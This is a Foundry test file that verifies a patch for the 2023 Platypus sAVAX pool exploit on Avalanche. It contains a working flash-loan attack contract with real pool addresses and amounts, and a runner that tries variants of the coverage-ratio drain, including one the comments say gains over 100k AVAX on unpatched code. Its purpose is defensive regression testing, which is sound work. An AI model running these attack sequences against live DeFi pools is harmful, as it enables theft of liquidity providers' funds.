// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Platypus sAVAX pool exploit (Oct 2023).
//
// The fix (patch/fix.diff), in PoolSAvax._withdraw():
//  1. keep the `enoughCash` flag that _withdrawFrom() returns and revert with 'N_ENOUGH_CASH'
//     when it is false (the check withdrawFromOtherAsset() already makes), so a withdrawal can
//     no longer pay out only the remaining cash while burning the LP's full liability;
//  2. revert with 'COV_RATIO_LOW' when the withdrawal would leave the asset's coverage below the
//     pool's own xThreshold. Check 1 alone is not enough: a withdrawal sized to the cash still
//     removes more liability than cash (the withdrawal fee stays in cash), drops the asset into
//     the slippage curve's linear tail, and the same swap sequence then drains the pool
//     (test_patched_withinCashManipulationLoses, control).
//
// patch/runtime/<impl>.hex is patch/src/contracts/pool/PoolSAvax.sol compiled by
// patch/build-runtime.py with the verified settings (solc 0.8.9, optimizer 200 runs; the
// unmodified verified source reproduces the deployed runtime byte for byte). It is etched
// over the PoolSAvax implementation behind the pool proxy. Forge-only: the Playground
// bundle has no source view for PoolSAvax, so there is no Patched mode.
//
// Run offline: _shared/run_poc.sh 2023-10-Platypus03_exp -vv

interface IPlatypusPoolP {
    function deposit(address token, uint256 amount, address to, uint256 deadline) external returns (uint256);
    function withdraw(
        address token,
        uint256 liquidity,
        uint256 minimumAmount,
        address to,
        uint256 deadline
    ) external returns (uint256);
    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minimumToAmount,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256);
    function quotePotentialWithdraw(address token, uint256 liquidity)
        external
        view
        returns (uint256 amount, uint256 fee, bool enoughCash);
}

interface IPlatypusAsset {
    function cash() external view returns (uint256);
    function liability() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

IERC20 constant WAVAX = IERC20(0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7);
IERC20 constant SAVAX = IERC20(0x2b2C81e08f1Af8835a78Bb2A90AE924ACE0eA4bE);
IPlatypusAsset constant LP_AVAX = IPlatypusAsset(0xC73eeD4494382093C6a7C284426A9a00f6C79939);
IPlatypusAsset constant LP_sAVAX = IPlatypusAsset(0xA2A7EE49750Ff12bb60b407da2531dB3c50A1789);
IPlatypusPoolP constant POOL = IPlatypusPoolP(0x4658EA7e9960D6158a261104aAA160cC953bb6ba);
IAaveFlashloan constant AAVE_V3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);

/// The DeFiHackLabs attack from test/Platypus03_exp.sol (same flash loan, same calls, same
/// amounts), moved into its own contract so it can run against both versions.
contract Platypus03Attacker {
    function run() external {
        WAVAX.approve(address(POOL), type(uint256).max);
        SAVAX.approve(address(POOL), type(uint256).max);

        address[] memory assets = new address[](2);
        assets[0] = address(WAVAX);
        assets[1] = address(SAVAX);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 1_054_969 * 1e18;
        amounts[1] = 950_996 * 1e18;
        uint256[] memory modes = new uint256[](2);
        AAVE_V3.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external payable returns (bool) {
        WAVAX.approve(address(AAVE_V3), amounts[0] + premiums[0]);
        SAVAX.approve(address(AAVE_V3), amounts[1] + premiums[1]);

        POOL.deposit(address(WAVAX), amounts[0], address(this), block.timestamp + 1000);
        POOL.deposit(address(SAVAX), amounts[1] / 3, address(this), block.timestamp + 1000);

        POOL.swap(address(SAVAX), address(WAVAX), 600_000 * 1e18, 0, address(this), block.timestamp + 1000);
        // the insolvent withdraw: pays out the remaining WAVAX cash, burns ~1,020,000 liability
        POOL.withdraw(address(WAVAX), 1_020_000 * 1e18, 0, address(this), block.timestamp + 1000);

        POOL.swap(address(WAVAX), address(SAVAX), 1_200_000 * 1e18, 0, address(this), block.timestamp + 1000);

        POOL.withdraw(address(WAVAX), LP_AVAX.balanceOf(address(this)), 0, address(this), block.timestamp + 1000);
        POOL.swap(address(SAVAX), address(WAVAX), 600_000 * 1e18, 0, address(this), block.timestamp + 1000);
        POOL.withdraw(address(SAVAX), LP_sAVAX.balanceOf(address(this)), 0, address(this), block.timestamp + 1000);
        return true;
    }
}

interface IStakedAvaxRate {
    function getPooledAvaxByShares(uint256 shares) external view returns (uint256);
}

/// The attack's deposit -> drain swap -> pivot withdraw -> re-fill swap -> withdraw -> swap ->
/// withdraw sequence, run on the attacker's own capital (no flash loan, so a losing run does not
/// simply revert on repayment). `original = true` replays the attack's own amounts. Otherwise the
/// drain swap, the pivot withdrawal (in bps of the largest liquidity whose
/// quotePotentialWithdraw() has enoughCash) and the re-fill swap are scaled, and every swap and
/// withdrawal is cut down until the pool accepts it.
contract SequenceRunner {
    function run(bool original, uint256 drainBps, uint256 pivotBps, uint256 swapBackBps) external {
        WAVAX.approve(address(POOL), type(uint256).max);
        SAVAX.approve(address(POOL), type(uint256).max);
        uint256 dl = block.timestamp + 1000;

        POOL.deposit(address(WAVAX), 1_054_969 * 1e18, address(this), dl);
        POOL.deposit(address(SAVAX), uint256(950_996 * 1e18) / 3, address(this), dl);
        // drain WAVAX cash (the attack swaps 600,000 sAVAX in)
        if (original) POOL.swap(address(SAVAX), address(WAVAX), 600_000 * 1e18, 0, address(this), dl);
        else _swap(SAVAX, WAVAX, (600_000 * 1e18 * drainBps) / 10_000, dl);

        // the pivot withdrawal
        uint256 pivot = original ? 1_020_000 * 1e18 : (maxPayable(WAVAX, LP_AVAX) * pivotBps) / 10_000;
        if (original) POOL.withdraw(address(WAVAX), pivot, 0, address(this), dl);
        else if (pivot > 1e12) _tryWithdraw(WAVAX, pivot, dl);

        // re-fill the WAVAX asset (the attack swaps 1,200,000 WAVAX in), then unwind
        _swap(WAVAX, SAVAX, (_min(1_200_000 * 1e18, WAVAX.balanceOf(address(this))) * swapBackBps) / 10_000, dl);
        _withdraw(original, WAVAX, LP_AVAX, dl);
        _swap(SAVAX, WAVAX, _min(600_000 * 1e18, SAVAX.balanceOf(address(this))), dl);
        _withdraw(original, SAVAX, LP_sAVAX, dl);
        _withdraw(original, WAVAX, LP_AVAX, dl); // whatever WAVAX LP the asset can pay out now
    }

    /// Swap `amount`, or the largest amount (halving) the pool's to-asset has the cash for.
    function _swap(IERC20 from, IERC20 to, uint256 amount, uint256 dl) internal {
        for (uint256 i; i < 30 && amount > 1e18; i++) {
            try POOL.swap(address(from), address(to), amount, 0, address(this), dl) {
                return;
            } catch {
                amount /= 2;
            }
        }
    }

    function _withdraw(bool original, IERC20 token, IPlatypusAsset asset, uint256 dl) internal {
        uint256 liq = original ? asset.balanceOf(address(this)) : maxPayable(token, asset);
        if (liq <= 1e12) return;
        if (original) POOL.withdraw(address(token), liq, 0, address(this), dl);
        else _tryWithdraw(token, liq, dl);
    }

    /// Withdraw `liq`, or 90% of it (repeatedly) while the pool refuses the withdrawal.
    function _tryWithdraw(IERC20 token, uint256 liq, uint256 dl) internal {
        for (uint256 i; i < 60 && liq > 1e12; i++) {
            try POOL.withdraw(address(token), liq, 0, address(this), dl) {
                return;
            } catch {
                liq = (liq * 9) / 10;
            }
        }
    }

    /// Largest liquidity (up to our LP balance) that the asset can pay in full.
    function maxPayable(IERC20 token, IPlatypusAsset asset) public view returns (uint256) {
        uint256 hi = asset.balanceOf(address(this));
        if (hi == 0 || _payable(token, hi)) return hi;
        uint256 lo = 0;
        while (hi - lo > 1e12) {
            uint256 mid = (lo + hi) / 2;
            if (_payable(token, mid)) lo = mid;
            else hi = mid;
        }
        return lo;
    }

    function _payable(IERC20 token, uint256 liq) internal view returns (bool) {
        try POOL.quotePotentialWithdraw(address(token), liq) returns (uint256, uint256, bool enoughCash) {
            return enoughCash;
        } catch {
            return false;
        }
    }

    function _min(uint256 a, uint256 b) internal pure returns (uint256) {
        return a < b ? a : b;
    }
}

contract Platypus03PatchTest is Test {
    address constant POOL_IMPL = 0xe5c84C7630A505B6adF69B5594d0Ff7fEDd5F447; // PoolSAvax behind the proxy
    string constant PATCHED_RUNTIME = "patch/runtime/0xe5c84c7630a505b6adf69b5594d0ff7fedd5f447.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 36_346_397);
        vm.label(address(WAVAX), "WAVAX");
        vm.label(address(SAVAX), "SAVAX");
        vm.label(address(LP_AVAX), "LP_AVAX");
        vm.label(address(LP_sAVAX), "LP_sAVAX");
        vm.label(address(AAVE_V3), "aaveV3");
        vm.label(address(POOL), "PlatypusPool");
        vm.label(POOL_IMPL, "PoolSAvax");
    }

    function _applyPatch() internal {
        vm.etch(POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _poolHoldings() internal view returns (uint256 wavax, uint256 savax) {
        wavax = WAVAX.balanceOf(address(LP_AVAX));
        savax = SAVAX.balanceOf(address(LP_sAVAX));
    }

    /// Control: on the original code the zero-capital attack walks away with WAVAX and sAVAX
    /// taken from the pool's assets.
    function test_vulnerable_poolDrained() public {
        (uint256 wavaxBefore, uint256 savaxBefore) = _poolHoldings();
        Platypus03Attacker attacker = new Platypus03Attacker();
        attacker.run();
        (uint256 wavaxAfter, uint256 savaxAfter) = _poolHoldings();

        uint256 gotWavax = WAVAX.balanceOf(address(attacker));
        uint256 gotSavax = SAVAX.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WAVAX profit", gotWavax, 18);
        emit log_named_decimal_uint("vulnerable: attacker sAVAX profit", gotSavax, 18);
        emit log_named_decimal_uint("vulnerable: WAVAX asset lost", wavaxBefore - wavaxAfter, 18);
        emit log_named_decimal_uint("vulnerable: sAVAX asset lost", savaxBefore - savaxAfter, 18);
        assertGt(gotWavax, 20_000e18, "attack should net > 20k WAVAX");
        assertGt(gotSavax, 20_000e18, "attack should net > 20k sAVAX");
        assertLt(wavaxAfter, wavaxBefore, "WAVAX asset should lose tokens");
        assertLt(savaxAfter, savaxBefore, "sAVAX asset should lose tokens");
    }

    /// Same attack against the patched pool: the insolvent withdraw reverts with
    /// N_ENOUGH_CASH, the whole flash-loan transaction unwinds, the pool keeps its funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 wavaxBefore, uint256 savaxBefore) = _poolHoldings();
        uint256 cashBefore = LP_AVAX.cash();
        uint256 liabilityBefore = LP_AVAX.liability();

        Platypus03Attacker attacker = new Platypus03Attacker();
        vm.expectRevert(bytes("N_ENOUGH_CASH"));
        attacker.run();

        (uint256 wavaxAfter, uint256 savaxAfter) = _poolHoldings();
        emit log_named_decimal_uint("patched: attacker WAVAX", WAVAX.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker sAVAX", SAVAX.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: WAVAX asset holds", wavaxAfter, 18);
        emit log_named_decimal_uint("patched: sAVAX asset holds", savaxAfter, 18);
        assertEq(WAVAX.balanceOf(address(attacker)), 0, "attacker gets no WAVAX");
        assertEq(SAVAX.balanceOf(address(attacker)), 0, "attacker gets no sAVAX");
        assertEq(wavaxAfter, wavaxBefore, "WAVAX asset keeps its tokens");
        assertEq(savaxAfter, savaxBefore, "sAVAX asset keeps its tokens");
        assertEq(LP_AVAX.cash(), cashBefore, "WAVAX cash unchanged");
        assertEq(LP_AVAX.liability(), liabilityBefore, "WAVAX liability unchanged");
    }

    /// Honest LPs still deposit and withdraw on the patched pool, in both assets, and receive
    /// exactly what quotePotentialWithdraw() quotes (the under-covered WAVAX asset still has
    /// the cash to pay them).
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address lp = makeAddr("honestLP");
        _depositWithdraw(lp, WAVAX, LP_AVAX, 1_000e18);
        _depositWithdraw(lp, SAVAX, LP_sAVAX, 1_000e18);
    }

    function _depositWithdraw(address lp, IERC20 token, IPlatypusAsset asset, uint256 amount) internal {
        deal(address(token), lp, amount);
        vm.startPrank(lp);
        token.approve(address(POOL), amount);
        uint256 liquidity = POOL.deposit(address(token), amount, lp, block.timestamp + 1000);
        assertEq(asset.balanceOf(lp), liquidity, "LP tokens minted");

        (uint256 quoted,, bool enoughCash) = POOL.quotePotentialWithdraw(address(token), liquidity);
        assertTrue(enoughCash, "the asset has the cash for this withdrawal");
        uint256 cashBefore = asset.cash();
        uint256 got = POOL.withdraw(address(token), liquidity, quoted, lp, block.timestamp + 1000);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: deposited", amount, 18);
        emit log_named_decimal_uint("patched: withdrawn", got, 18);
        assertEq(got, quoted, "withdraw pays the quoted amount");
        assertEq(token.balanceOf(lp), got, "LP received the tokens");
        assertGt(got, (amount * 99) / 100, "at most a small withdrawal fee");
        assertLe(got, amount, "no more than deposited");
        assertEq(asset.balanceOf(lp), 0, "LP tokens burned");
        assertEq(cashBefore - asset.cash(), got, "cash reduced by the payout");
    }

    /// Beyond the replayed transaction: is the coverage-ratio manipulation itself gone? The
    /// attack's deposit / drain swap / pivot withdraw / re-fill swap / withdraw / swap / withdraw
    /// sequence, on the attacker's own capital (no flash loan, so a losing run is measured instead
    /// of reverting on repayment), with every withdrawal sized to what the pool accepts. Grid:
    /// drain swap 50/100/130% of the attack's 600,000 sAVAX; pivot withdrawal 100/75/50/25/0% of
    /// the largest fully payable size (cut by 10% steps while the pool refuses it); re-fill swap
    /// 100/50% of the attack's 1,200,000 WAVAX. Value is counted in AVAX at the pool's own sAVAX
    /// rate, leftover LP tokens at their full liability share (an upper bound).
    /// Controls first, on the original code: the attack's own amounts gain value, and so does the
    /// variant whose pivot withdrawal stays within cash (the withdrawal fee then removes the
    /// extra liability) -- the variant a cash check alone does not stop.
    function test_patched_withinCashManipulationLoses() public {
        uint256 rate = IStakedAvaxRate(address(SAVAX)).getPooledAvaxByShares(1e18);

        uint256 snap = vm.snapshotState();
        (int256 gain,) = _runSequence(true, 10_000, 0, 10_000, rate);
        emit log_named_decimal_int("vulnerable, attack amounts: attacker gain (AVAX)", gain, 18);
        assertGt(gain, 0, "control: the attack sequence gains value on the original code");
        vm.revertToState(snap);
        (gain,) = _runSequence(false, 10_000, 10_000, 10_000, rate);
        emit log_named_decimal_int("vulnerable, pivot within cash: attacker gain (AVAX)", gain, 18);
        assertGt(gain, 100_000e18, "control: the within-cash variant gains > 100k AVAX on the original code");
        vm.revertToState(snap);

        _applyPatch();
        snap = vm.snapshotState();
        uint16[3] memory drainBps = [uint16(5_000), 10_000, 13_000];
        uint16[5] memory pivotBps = [uint16(10_000), 7_500, 5_000, 2_500, 0];
        uint16[2] memory refillBps = [uint16(10_000), 5_000];
        int256 best = type(int256).min;
        for (uint256 d; d < drainBps.length; d++) {
            for (uint256 i; i < pivotBps.length; i++) {
                for (uint256 j; j < refillBps.length; j++) {
                    int256 poolGain;
                    (gain, poolGain) = _runSequence(false, drainBps[d], pivotBps[i], refillBps[j], rate);
                    vm.revertToState(snap);
                    assertLt(gain, 0, "patched: the manipulation loses value");
                    assertGt(poolGain, 0, "patched: the pool's assets end with more than they had");
                    if (gain > best) best = gain;
                }
            }
        }
        emit log_named_decimal_int("patched, best of 30 variants: attacker gain (AVAX)", best, 18);
    }

    /// Runs the sequence on fresh capital; returns the attacker's value change and the change
    /// in the token value the two pool assets hold, in AVAX.
    function _runSequence(bool original, uint256 drainBps, uint256 pivotBps, uint256 swapBackBps, uint256 rate)
        internal
        returns (int256 attackerGain, int256 poolGain)
    {
        SequenceRunner r = new SequenceRunner();
        deal(address(WAVAX), address(r), 1_054_969 * 1e18);
        deal(address(SAVAX), address(r), 950_996 * 1e18);
        uint256 v0 = _value(address(r), rate);
        uint256 p0 = _poolValue(rate);
        r.run(original, drainBps, pivotBps, swapBackBps);
        attackerGain = int256(_value(address(r), rate)) - int256(v0);
        poolGain = int256(_poolValue(rate)) - int256(p0);
    }

    /// Tokens plus leftover LP at its liability share, in AVAX at the given sAVAX rate.
    function _value(address who, uint256 rate) internal view returns (uint256) {
        uint256 lpAvax = LP_AVAX.balanceOf(who);
        uint256 lpSavax = LP_sAVAX.balanceOf(who);
        uint256 wavax = WAVAX.balanceOf(who) + (lpAvax == 0 ? 0 : (LP_AVAX.liability() * lpAvax) / LP_AVAX.totalSupply());
        uint256 savax =
            SAVAX.balanceOf(who) + (lpSavax == 0 ? 0 : (LP_sAVAX.liability() * lpSavax) / LP_sAVAX.totalSupply());
        return wavax + (savax * rate) / 1e18;
    }

    function _poolValue(uint256 rate) internal view returns (uint256) {
        (uint256 w, uint256 sv) = _poolHoldings();
        return w + (sv * rate) / 1e18;
    }
}
